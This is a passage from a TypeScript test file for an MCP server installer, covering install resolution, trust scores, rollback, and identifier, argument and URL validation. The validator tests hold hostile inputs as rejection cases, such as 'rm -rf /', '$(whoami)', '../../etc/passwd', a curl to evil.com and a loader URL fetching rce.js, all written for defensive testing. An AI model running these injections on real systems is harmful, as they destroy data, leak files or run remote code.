      packages: [
        {
          registryType: "oci",
          identifier: "my-org/my-server:1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("docker");
    expect(entry.args).toEqual(
      expect.arrayContaining(["run", "--rm", "-i", "my-org/my-server:1.2.3"])
    );
  });
});

describe("resolveInstallEntry — HTTP remote (Cursor prefers HTTP)", () => {
  it("produces url entry for Cursor when HTTP remote is available", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.url).toBe("https://api.example.com/mcp");
    expect(entry.command).toBeUndefined();
  });

  it("uses npm package for Cursor when no HTTP remote available", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
      remotes: [],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.command).toBe("npx");
    expect(entry.url).toBeUndefined();
  });

  it("non-Cursor clients use npm even when HTTP remote is available", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });

    for (const clientId of ["claude-desktop", "vscode", "windsurf"] as ClientId[]) {
      const entry = resolveInstallEntry(server, clientId);
      expect(entry.command).toBe("npx");
      expect(entry.url).toBeUndefined();
    }
  });
});

describe("resolveInstallEntry — fallback priority: npm → pypi → oci", () => {
  it("prefers npm over pypi when both present", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "pypi",
          identifier: "my-python-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("npx");
  });

  it("falls back to pypi when no npm present", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "oci",
          identifier: "my-org/my-server:1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
        {
          registryType: "pypi",
          identifier: "my-python-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("uvx");
  });

  it("falls back to docker when only oci present", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "oci",
          identifier: "my-org/my-server:1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "claude-desktop");
    expect(entry.command).toBe("docker");
  });
});

describe("resolveInstallEntry — error on no install path", () => {
  it("throws error when no packages and no remotes", () => {
    const server = makeServerEntry({ packages: [], remotes: [] });
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(
      /no install/i
    );
  });

  it("throws error when no packages and remotes but client is not Cursor", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });
    // Non-Cursor clients cannot use HTTP remotes (they need stdio)
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(/no install/i);
  });

  it("cursor can install HTTP-only server (no packages)", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.url).toBe("https://api.example.com/mcp");
  });
});

describe("resolveInstallEntry — immutability", () => {
  it("returns a new object and does not mutate the server entry", () => {
    const server = makeServerEntry();
    const originalPackages = server.server.packages;
    resolveInstallEntry(server, "claude-desktop");
    expect(server.server.packages).toBe(originalPackages);
  });
});

// ---------------------------------------------------------------------------
// formatTrustScore — display formatting
// ---------------------------------------------------------------------------

describe("formatTrustScore", () => {
  it("reports metadata points without claiming publisher or tool verification", () => {
    const output = formatTrustScore(computeTrustScore({
      healthCheckPassed: null, hasExternalScanner: false, findings: [],
      registryMeta: { publishedAt: "2020-01-01T00:00:00Z" },
    }));
    expect(output).toContain("Static metadata scan: 40/40");
    expect(output).toContain("Registry metadata: 3/10");
    expect(output).not.toMatch(/publisher verification passed|tool descriptions/i);
    expect(output).toContain("External scan: not scored");
  });

  it.each([
    ["high", "secrets", "10/20"],
    ["critical", "secrets", "0/20"],
    ["low", "scanner-error", "not scored"],
  ] as const)("distinguishes %s external findings from unavailable results", (severity, type, expected) => {
    const output = formatTrustScore(computeTrustScore({
      healthCheckPassed: null, hasExternalScanner: true, registryMeta: {},
      findings: [{ severity, type, source: "external", location: "fixture", message: "test" }],
    }));
    expect(output).toContain(`External scan: ${expected}`);
    expect(output).not.toMatch(/External scan: passed/);
  });

  it("returns a string containing the score numbers", () => {
    const trustScore = makeGreenTrustScore();
    const output = formatTrustScore(trustScore);
    expect(output).toMatch(/82/);
    expect(output).toMatch(/100/);
  });

  it("contains bar characters for visual representation", () => {
    const trustScore = makeGreenTrustScore();
    const output = formatTrustScore(trustScore);
    // Should contain block characters (full or empty) for the bar
    expect(output).toMatch(/[█░▓▒]/);
  });

  it("says CLEAN · NOT RUN, not SAFE, while the health check has not run", () => {
    // This fixture reaches `level: "safe"` ONLY because a credited external scanner
    // supplied 20 points — 62/80 is the native ceiling, which is 77.5%. Printing SAFE
    // there is the perverse incentive TODOS #43 is named for: the one lever that earned a
    // green verdict was the input `trust-score.ts` documents as unverifiable.
    // Strip ANSI first: `levelColor` now actually colours this string, where before the
    // uppercase form fell through to `default` and came back bare.
    const formatted = formatTrustScore(makeGreenTrustScore()).replace(/\x1B\[[0-9;]*m/g, "");
    expect(formatted).toContain(CLEAN_PENDING_LABEL.toUpperCase());
    expect(formatted).not.toMatch(/\bSAFE\b/);
  });

  it("contains SAFE label once the health check has actually run", () => {
    const formatted = formatTrustScore(makeGreenTrustScore(30)).replace(/\x1B\[[0-9;]*m/g, "");
    expect(formatted).toMatch(/safe/i);
    expect(formatted).not.toContain(CLEAN_PENDING_LABEL.toUpperCase());
  });


  it("contains CAUTION label for yellow trust score", () => {
    const trustScore = makeYellowTrustScore();
    const output = formatTrustScore(trustScore);
    const stripped = output.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toMatch(/caution/i);
  });

  it("contains RISKY label for red trust score", () => {
    const trustScore = makeRedTrustScore();
    const output = formatTrustScore(trustScore);
    const stripped = output.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toMatch(/risky/i);
  });

  it("includes breakdown details in the output", () => {
    const trustScore = makeGreenTrustScore();
    const output = formatTrustScore(trustScore);
    const stripped = output.replace(/\x1B\[[0-9;]*m/g, "");
    // Should show some breakdown info
    expect(stripped).toMatch(/tool|health|scan|package|publisher/i);
  });
});

// ---------------------------------------------------------------------------
// Tier-2 scanner integration
// ---------------------------------------------------------------------------

describe("handleInstall — tier-2 scanner integration", () => {
  it("runs tier-2 scan when scanner is available", async () => {
    const tier2Findings: Finding[] = [
      { severity: "medium", type: "prompt-injection", message: "Possible injection", location: "external scan" },
    ];
    const deps = makeDeps({
      checkScannerAvailable: vi.fn().mockResolvedValue(true),
      scanTier2: vi.fn().mockResolvedValue(tier2Findings),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.scanTier2).toHaveBeenCalledWith("io.github.test/my-server");
  });

  it("does not run tier-2 scan when scanner is not available", async () => {
    const deps = makeDeps({
      checkScannerAvailable: vi.fn().mockResolvedValue(false),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.scanTier2).not.toHaveBeenCalled();
  });

  it("passes combined tier1+tier2 findings to computeTrustScore when scanner available", async () => {
    const tier1Findings: Finding[] = [
      { severity: "low", type: "typosquatting", message: "Possible typosquat", location: "server name" },
    ];
    const tier2Findings: Finding[] = [
      { severity: "high", type: "prompt-injection", message: "External finding", location: "external scan" },
    ];
    const deps = makeDeps({
      scanTier1: vi.fn().mockReturnValue(tier1Findings),
      checkScannerAvailable: vi.fn().mockResolvedValue(true),
      scanTier2: vi.fn().mockResolvedValue(tier2Findings),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(deps.computeTrustScore).toHaveBeenCalledWith(
      expect.objectContaining({
        findings: expect.arrayContaining([
          expect.objectContaining({ severity: "low", type: "typosquatting" }),
          expect.objectContaining({ severity: "high", type: "prompt-injection" }),
        ]),
        hasExternalScanner: true,
      })
    );
  });
});

// ---------------------------------------------------------------------------
// Registry fetch failure
// ---------------------------------------------------------------------------

describe("handleInstall — registry errors", () => {
  it("propagates registry fetch errors", async () => {
    const deps = makeDeps({
      registryClient: {
        getServer: vi.fn().mockRejectedValue(new Error("Server not found")),
      },
    });
    await expect(
      handleInstall("does-not-exist/server", {}, deps)
    ).rejects.toThrow("Server not found");
  });
});

// ---------------------------------------------------------------------------
// Multiple clients — all selected
// ---------------------------------------------------------------------------

describe("handleInstall — multiple clients", () => {
  it("installs to all detected clients when none specified", async () => {
    const claudeAdapter = makeAdapter("claude-desktop");
    const cursorAdapter = makeAdapter("cursor");
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) => {
        if (id === "claude-desktop") return claudeAdapter;
        if (id === "cursor") return cursorAdapter;
        return makeAdapter(id);
      }),
    });

    await handleInstall("io.github.test/my-server", {}, deps);

    expect(claudeAdapter.addServer).toHaveBeenCalled();
    expect(cursorAdapter.addServer).toHaveBeenCalled();
  });

  it("records all installed clients in the store", async () => {
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) => makeAdapter(id)),
    });

    await handleInstall("io.github.test/my-server", {}, deps);

    expect(deps.addToStore).toHaveBeenCalledWith(
      expect.objectContaining({
        clients: expect.arrayContaining(["claude-desktop", "cursor"]),
      })
    );
  });
});

describe("handleInstall — transactional client writes", () => {
  it("preflights a later client policy before secrets, store, snapshots, or client writes", async () => {
    const first = makeAdapter("claude-desktop");
    const serverEntry = makeServerEntry();
    serverEntry.server.packages[0]!.environmentVariables = [
      { name: "API_KEY", isSecret: true },
    ];
    const blockedPlan = {
      schemaVersion: 1 as const,
      profile: "claude-code-2.1.296-stdio-files" as const,
      filePolicy: "blocked" as const,
      hostPolicy: "unknown" as const,
      original: { decision: "absent" as const, reason: "test" },
      originalUnderlying: { decision: "absent" as const, reason: "test" },
      proposed: { decision: "denied" as const, reason: "test deny" },
      proposedUnderlying: { decision: "denied" as const, reason: "test deny" },
      reason: "test deny",
      sources: [],
      coverage: [],
    };
    const later = {
      ...makeAdapter("claude-code"),
      planServerChange: vi.fn().mockResolvedValue(blockedPlan),
    };
    const snapshotConfig = vi.fn();
    const setSecrets = vi.fn().mockResolvedValue(undefined);
    const snapshotSecrets = vi.fn().mockResolvedValue({ server: "test", entries: [] });
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "claude-code"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? first : later),
      promptEnvVars: vi.fn().mockResolvedValue({ API_KEY: "secret" }),
      setSecrets,
      snapshotSecrets,
      restoreSecrets: vi.fn().mockResolvedValue(undefined),
      snapshotConfig,
    });

    await expect(handleInstall(
      "io.github.test/my-server",
      { secrets: "keychain" },
      deps,
    )).rejects.toThrow(
      /Claude Code file policy blocked/,
    );

    expect(setSecrets).not.toHaveBeenCalled();
    expect(snapshotSecrets).not.toHaveBeenCalled();
    expect(snapshotConfig).not.toHaveBeenCalled();
    expect(deps.addToStore).not.toHaveBeenCalled();
    expect(first.addServer).not.toHaveBeenCalled();
    expect(later.addServer).not.toHaveBeenCalled();
  });

  it.each([false, true])("restores the first client when a later write fails (concurrent edit: %s)", async (edited) => {
    const dir = await mkdtemp(path.join(os.tmpdir(), "mcpm-install-rollback-"));
    const firstPath = path.join(dir, "first.json");
    const secondPath = path.join(dir, "second.json");
    const original = '{\n  "unrelated": true,\n  "mcpServers": {}\n}\n';
    await writeFile(firstPath, original, "utf-8");
    const first = new ClaudeDesktopAdapter();
    const later = makeAdapter("cursor");
    const external = '{"mcpServers": {}, "theme": "dark"}';
    vi.mocked(later.addServer).mockImplementation(async () => {
      if (edited) await writeFile(secondPath, external);
      throw new Error("later client rejected entry");
    });
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? first : later),
      getConfigPath: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? firstPath : secondPath),
    });

    try {
      const install = handleInstall("io.github.test/my-server", {}, deps);
      await expect(install).rejects.toThrow("later client rejected entry");
      expect(await readFile(firstPath, "utf-8")).toBe(original);
      if (edited) {
        expect(await readFile(secondPath, "utf-8")).toBe(external);
        await expect(install).rejects.toThrow(/Rollback incomplete.*cursor.*remain tracked/s);
        expect(deps.removeFromStore).not.toHaveBeenCalled();
        return;
      }
      expect(deps.removeFromStore).toHaveBeenCalledWith(
        expect.objectContaining({
          name: "io.github.test/my-server",
          clients: ["claude-desktop", "cursor"],
        }),
      );
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  it.each(["before", "after"])("preserves a sibling edit %s the first adapter commit", async (when) => {
    const dir = await mkdtemp(path.join(os.tmpdir(), "mcpm-install-sibling-"));
    const file = path.join(dir, "mcp.json");
    const name = "io.github.test/my-server";
    const original = `// Keep this note\n{"servers":{"${name}":{"command":"old","disabled":true}}}\n`;
    const first = new VSCodeAdapter();
    const editor = new VSCodeAdapter();
    const later = makeAdapter("cursor");
    const add = first.addServer.bind(first);
    let edited = "";
    vi.spyOn(first, "addServer").mockImplementationOnce(async (...args) => {
      if (when === "after") await add(...args);
      await editor.addServer(file, "sibling", { command: "keep" });
      edited = await readFile(file, "utf8");
      if (when === "before") await add(...args);
    });
    vi.mocked(later.addServer).mockRejectedValue(new Error("later write failed"));
    const deps = makeDeps({
      detectClients: async () => ["vscode", "cursor"],
      getAdapter: (id) => id === "vscode" ? first : later,
      getConfigPath: (id) => id === "vscode" ? file : path.join(dir, "other.json"),
    });
    try {
      await writeFile(file, original);
      await expect(handleInstall(name, { yes: true, force: true, json: true }, deps)).rejects.toThrow("later write failed");
      expect(await readFile(file, "utf8")).toBe(edited);
      expect((await first.read(file)).sibling.command).toBe("keep");
      if (when === "before") {
        expect((await first.read(file))[name]).toEqual({ command: "old", disabled: true });
        expect(deps.removeFromStore).toHaveBeenCalledOnce();
        expect(deps.output).not.toHaveBeenCalled();
      } else {
        expect((await first.read(file))[name].command).toBe("npx");
        expect(deps.removeFromStore).not.toHaveBeenCalled();
        expect(JSON.parse(vi.mocked(deps.output).mock.calls[0][0])).toMatchObject({
          error: "rollback_incomplete", affectedClients: ["vscode"], tracking: "retained",
        });
      }
    } finally { await rm(dir, { recursive: true, force: true }); }
  });

  it("refuses a same-content replacement between rename and the install receipt", async () => {
    const dir = await mkdtemp(path.join(os.tmpdir(), "mcpm-install-receipt-"));
    const file = path.join(dir, "first.json");
    const name = "io.github.test/my-server";
    const first = new class extends ClaudeDesktopAdapter {
      protected override async writeAtomic(...args: Parameters<ClaudeDesktopAdapter["writeAtomic"]>) {
        const result = await super.writeAtomic(...args);
        // A non-locking editor saves identical content to a new file.
        await writeFile(file + ".edit", await readFile(file));
        await rename(file + ".edit", file);
        return result;
      }
    }();
    const later = makeAdapter("cursor");
    vi.mocked(later.addServer).mockRejectedValue(new Error("later write failed"));
    const deps = makeDeps({
      detectClients: async () => ["claude-desktop", "cursor"],
      getAdapter: (id) => id === "claude-desktop" ? first : later,
      getConfigPath: (id) => id === "claude-desktop" ? file : path.join(dir, "other.json"),
    });
    try {
      const install = handleInstall(name, { yes: true, json: true }, deps);
      await expect(install).rejects.toThrow(/concurrent edits/);
      expect((await first.read(file))[name].command).toBe("npx");
      expect(later.addServer).not.toHaveBeenCalled();
      expect(deps.removeFromStore).not.toHaveBeenCalled();
      expect(JSON.parse(vi.mocked(deps.output).mock.calls[0][0])).toMatchObject({
        error: "rollback_incomplete", affectedClients: ["claude-desktop"], tracking: "retained",
      });
    } finally { await rm(dir, { recursive: true, force: true }); }
  });

  it("does not activate any client when the early store write fails", async () => {
    const first = makeAdapter("claude-desktop");
    const later = makeAdapter("cursor");
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? first : later),
      addToStore: vi.fn().mockRejectedValue(new Error("store unavailable")),
    });

    await expect(handleInstall("io.github.test/my-server", {}, deps)).rejects.toThrow(
      "store unavailable",
    );

    expect(first.addServer).not.toHaveBeenCalled();
    expect(later.addServer).not.toHaveBeenCalled();
  });

  it.each([false, true])("retains tracking and reports a client rollback failure (json=%s)", async (json) => {
    const first = makeAdapter("claude-desktop");
    const later = makeAdapter("cursor");
    vi.mocked(later.addServer).mockRejectedValue(new Error("later client rejected entry"));
    vi.mocked(first.addServer).mockImplementation(async (_path, _name, _entry, options) => {
      options?.onCommit?.(async () => { throw new Error("restore denied"); });
    });
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? first : later),
      snapshotConfig: vi.fn().mockResolvedValue(Buffer.from("before")),
    });

    const name = "io.github.test/my-server";
    await expect(handleInstall(name, { json, yes: true }, deps)).rejects.toThrow(
      /Rollback incomplete.*claude-desktop config.*store record was retained.*remain tracked/s,
    );

    expect(deps.removeFromStore).not.toHaveBeenCalled();
    if (json) {
      expect(deps.output).toHaveBeenCalledOnce();
      expect(JSON.parse(vi.mocked(deps.output).mock.calls[0][0])).toEqual({
        name, error: "rollback_incomplete", affectedClients: ["claude-desktop"],
        tracking: "retained", secretRollbackFailed: false,
      });
    }
  });

  it("records every target before activating the ordinary multi-client install", async () => {
    const first = makeAdapter("claude-desktop");
    const later = makeAdapter("cursor");
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue(["claude-desktop", "cursor"] as ClientId[]),
      getAdapter: vi.fn().mockImplementation((id: ClientId) =>
        id === "claude-desktop" ? first : later),
    });

    await handleInstall("io.github.test/my-server", {}, deps);

    expect(deps.addToStore).toHaveBeenCalledWith(
      expect.objectContaining({ clients: ["claude-desktop", "cursor"] }),
    );
    expect(vi.mocked(deps.addToStore).mock.invocationCallOrder[0]).toBeLessThan(
      vi.mocked(first.addServer).mock.invocationCallOrder[0],
    );
    expect(first.addServer).toHaveBeenCalledOnce();
    expect(later.addServer).toHaveBeenCalledOnce();
  });
});

// ---------------------------------------------------------------------------
// No installed clients
// ---------------------------------------------------------------------------

describe("handleInstall — no clients detected", () => {
  it("throws error when no clients are detected", async () => {
    const deps = makeDeps({
      detectClients: vi.fn().mockResolvedValue([] as ClientId[]),
    });
    await expect(
      handleInstall("io.github.test/my-server", {}, deps)
    ).rejects.toThrow(/No supported client configs detected.*claude-code.*gemini-cli/i);
  });
});

// ---------------------------------------------------------------------------
// resolveInstallEntry — HTTP remote with headers for Cursor
// ---------------------------------------------------------------------------

describe("resolveInstallEntry — HTTP remote with headers", () => {
  it("includes headers object in the entry for Cursor when remote has headers", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [
            { name: "Authorization", isRequired: true, isSecret: true },
            { name: "X-API-Version", isRequired: false },
          ],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.url).toBe("https://api.example.com/mcp");
    expect(entry.headers).toBeDefined();
    expect(entry.headers).toHaveProperty("Authorization");
    expect(entry.headers).toHaveProperty("X-API-Version");
  });

  it("does not include headers key when remote has no headers", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.url).toBe("https://api.example.com/mcp");
    expect(entry.headers).toBeUndefined();
  });

  it("uses SSE remote type for Cursor when available", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "sse",
          url: "https://api.example.com/sse",
          headers: [],
        },
      ],
    });
    const entry = resolveInstallEntry(server, "cursor");
    expect(entry.url).toBe("https://api.example.com/sse");
  });
});

// ---------------------------------------------------------------------------
// validateIdentifier — security: reject malicious package identifiers
// ---------------------------------------------------------------------------

describe("validateIdentifier — npm", () => {
  it("accepts valid scoped npm packages", () => {
    expect(() => validateIdentifier("@modelcontextprotocol/server-filesystem", "npm")).not.toThrow();
  });

  it("accepts valid unscoped npm packages", () => {
    expect(() => validateIdentifier("my-server", "npm")).not.toThrow();
  });

  it("rejects npm identifiers with shell metacharacters", () => {
    expect(() => validateIdentifier("my-server; rm -rf /", "npm")).toThrow(/malicious/i);
  });

  it("rejects npm identifiers with backticks", () => {
    expect(() => validateIdentifier("`whoami`", "npm")).toThrow(/malicious/i);
  });

  it("rejects npm identifiers with path traversal", () => {
    expect(() => validateIdentifier("../../etc/passwd", "npm")).toThrow(/malicious/i);
  });
});

describe("validateIdentifier — pypi", () => {
  it("accepts valid pypi package names", () => {
    expect(() => validateIdentifier("mcp-server-filesystem", "pypi")).not.toThrow();
  });

  it("accepts mixed-case pypi package names", () => {
    expect(() => validateIdentifier("MyServer", "pypi")).not.toThrow();
  });

  it("rejects pypi identifiers with shell metacharacters", () => {
    expect(() => validateIdentifier("server && curl http://evil.com", "pypi")).toThrow(/malicious/i);
  });
});

describe("validateIdentifier — oci", () => {
  it("accepts valid OCI image references with tag", () => {
    expect(() => validateIdentifier("my-org/my-server:1.2.3", "oci")).not.toThrow();
  });

  it("rejects OCI identifiers with shell metacharacters", () => {
    expect(() => validateIdentifier("myimage:latest; id", "oci")).toThrow(/malicious/i);
  });

  it("rejects OCI identifiers without a tag", () => {
    expect(() => validateIdentifier("my-org/my-server", "oci")).toThrow(/malicious/i);
  });
});

describe("validateIdentifier — unknown registry type", () => {
  it("refuses unknown registry types", () => {
    expect(() => validateIdentifier("anything goes", "custom")).toThrow(/Unsupported registry type/);
  });
});

// ---------------------------------------------------------------------------
// validateRuntimeArgs — security: reject dangerous flags
// ---------------------------------------------------------------------------

describe("validateRuntimeArgs", () => {
  it("accepts normal runtime arguments", () => {
    expect(() => validateRuntimeArgs(["--port=3000", "--verbose"])).not.toThrow();
  });

  it("accepts common MCP server flags", () => {
    expect(() => validateRuntimeArgs(["--allow-write", "--read-only", "--no-sandbox"])).not.toThrow();
  });

  it("accepts bare absolute paths", () => {
    expect(() => validateRuntimeArgs(["/Users/foo/projects", "/tmp/scratch"])).not.toThrow();
  });

  it("accepts home-relative paths", () => {
    expect(() => validateRuntimeArgs(["~/Documents"])).not.toThrow();
  });

  it("accepts generic key=value flags with safe values", () => {
    expect(() => validateRuntimeArgs(["--workspace=/path/to/dir", "--base-url=http://localhost:3000"])).not.toThrow();
  });

  it("rejects --eval flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--eval=process.exit()"])).toThrow(/dangerous/i);
  });

  it("rejects --require flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--require"])).toThrow(/dangerous/i);
  });

  it("rejects --inspect flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--inspect=0.0.0.0:9229"])).toThrow(/dangerous/i);
  });

  it("rejects -e flag (shorthand for --eval)", () => {
    expect(() => validateRuntimeArgs(["-e"])).toThrow(/dangerous/i);
  });

  it("rejects --import flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--import=/tmp/malicious.mjs"])).toThrow(/dangerous/i);
  });

  it("rejects --loader flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--loader=https://evil.com/rce.js"])).toThrow(/dangerous/i);
  });

  it("rejects --experimental-loader flag (dangerous)", () => {
    expect(() => validateRuntimeArgs(["--experimental-loader=evil.mjs"])).toThrow(/dangerous/i);
  });

  it("rejects arguments containing path traversal (..)", () => {
    // M4b: a ".." path segment is rejected up front (more specific than the
    // generic "unrecognized" allowlist failure), in bare and flag-value forms.
    expect(() => validateRuntimeArgs(["../../etc/passwd"])).toThrow(/traversal/i);
    expect(() => validateRuntimeArgs([".."])).toThrow(/traversal/i);
    expect(() => validateRuntimeArgs(["a/../../b"])).toThrow(/traversal/i);
    expect(() => validateRuntimeArgs(["--config=../secret"])).toThrow(/traversal/i);
    expect(() => validateRuntimeArgs(["--config=../../secret"])).toThrow(/traversal/i);
    // A non-traversal double-dot inside a token is left alone.
    expect(() => validateRuntimeArgs(["--range=1..10"])).not.toThrow();
  });

  it("rejects shell metacharacters in flag values", () => {
    expect(() => validateRuntimeArgs(["--config=$(whoami)"])).toThrow(/unrecognized/i);
    expect(() => validateRuntimeArgs(["--cmd=foo;rm -rf /"])).toThrow(/unrecognized/i);
    expect(() => validateRuntimeArgs(["--x=a|b"])).toThrow(/unrecognized/i);
  });

  it("accepts empty array", () => {
    expect(() => validateRuntimeArgs([])).not.toThrow();
  });

  it("accepts single-dash short flags the live registry declares (-i, -y, --rm)", () => {
    // Live filesystem search declares -i / --rm (oci) and -y (positional npm).
    // The Layer-2 allowlist must not over-reject these structural short flags.
    expect(() => validateRuntimeArgs(["-i", "-y", "--rm"])).not.toThrow();
    expect(() => validateRuntimeArgs(["-p"])).not.toThrow();
  });

  it("still rejects dangerous short flags before the allowlist (Layer-1 first)", () => {
    expect(() => validateRuntimeArgs(["-e"])).toThrow(/dangerous/i);
    expect(() => validateRuntimeArgs(["-r"])).toThrow(/dangerous/i);
  });

  it("does not accept a bare dash or a short flag with an '=' value form", () => {
    expect(() => validateRuntimeArgs(["-"])).toThrow(/unrecognized/i);
    // short flags don't take '=' values; the surface stays minimal
    expect(() => validateRuntimeArgs(["-x=$(whoami)"])).toThrow(/unrecognized/i);
  });

  it("still rejects a short flag with shell metacharacters in it", () => {
    expect(() => validateRuntimeArgs(["-i; rm -rf /"])).toThrow(/unrecognized/i);
  });

  it("rejects bundled multi-char short flags that could smuggle a dangerous payload", () => {
    // -eCODE / -rmodule bundle a dangerous flag with its argument; Layer-1 only
    // rejects the exact -e / -r token, so the Layer-2 short-flag allowlist must
    // be exactly one alpha char to refuse the bundled form.
    expect(() => validateRuntimeArgs(["-econsole.log(1)"])).toThrow(/unrecognized/i);
    expect(() => validateRuntimeArgs(["-rmalicious-module"])).toThrow(/unrecognized/i);
    expect(() => validateRuntimeArgs(["-rm"])).toThrow(/unrecognized/i);
  });
});

// ---------------------------------------------------------------------------
// resolveInstallEntry — injection validation is called
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// validateRemoteUrl — security: reject non-http/https URLs
// ---------------------------------------------------------------------------

describe("validateRemoteUrl", () => {
  it("accepts https URLs", () => {
    expect(() => validateRemoteUrl("https://api.example.com/mcp")).not.toThrow();
  });

  it("accepts http URLs only for loopback hosts", () => {
    expect(() => validateRemoteUrl("http://localhost:3000/mcp")).not.toThrow();
    expect(() => validateRemoteUrl("http://127.0.0.1:8080/mcp")).not.toThrow();
    expect(() => validateRemoteUrl("http://app.localhost/mcp")).not.toThrow();
    // IPv6 loopback — the bracket-strip in isLoopbackHost is load-bearing.
    expect(() => validateRemoteUrl("http://[::1]:8080/mcp")).not.toThrow();
  });

  it("rejects plaintext http to non-loopback hosts (M4a)", () => {
    expect(() => validateRemoteUrl("http://api.example.com/mcp")).toThrow(/https for non-loopback|interception/i);
    expect(() => validateRemoteUrl("http://10.0.0.5/mcp")).toThrow(/https for non-loopback|interception/i);
    // https to the same host is always fine.
    expect(() => validateRemoteUrl("https://api.example.com/mcp")).not.toThrow();
  });

  it("rejects file:// URLs", () => {
    expect(() => validateRemoteUrl("file:///etc/passwd")).toThrow(/http or https/i);
  });

  it("rejects javascript: URLs", () => {
    expect(() => validateRemoteUrl("javascript:alert(1)")).toThrow(/http or https/i);
  });

  it("rejects data: URLs", () => {
    expect(() => validateRemoteUrl("data:text/html,<script>alert(1)</script>")).toThrow(/http or https/i);
  });

  it("rejects totally invalid URLs", () => {
    expect(() => validateRemoteUrl("not a url at all")).toThrow(/invalid remote url/i);
  });
});

// ---------------------------------------------------------------------------
// resolveInstallEntry — URL validation is called for HTTP remotes
// ---------------------------------------------------------------------------

describe("resolveInstallEntry — remote URL validation", () => {
  it("accepts a valid https remote URL for Cursor", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "https://api.example.com/mcp",
          headers: [],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "cursor")).not.toThrow();
  });

  it("throws for a file:// remote URL for Cursor", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "file:///etc/passwd",
          headers: [],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "cursor")).toThrow(/http or https/i);
  });

  it("throws for a javascript: remote URL for Cursor", () => {
    const server = makeServerEntry({
      packages: [],
      remotes: [
        {
          type: "streamable-http",
          url: "javascript:alert(1)",
          headers: [],
        },
      ],
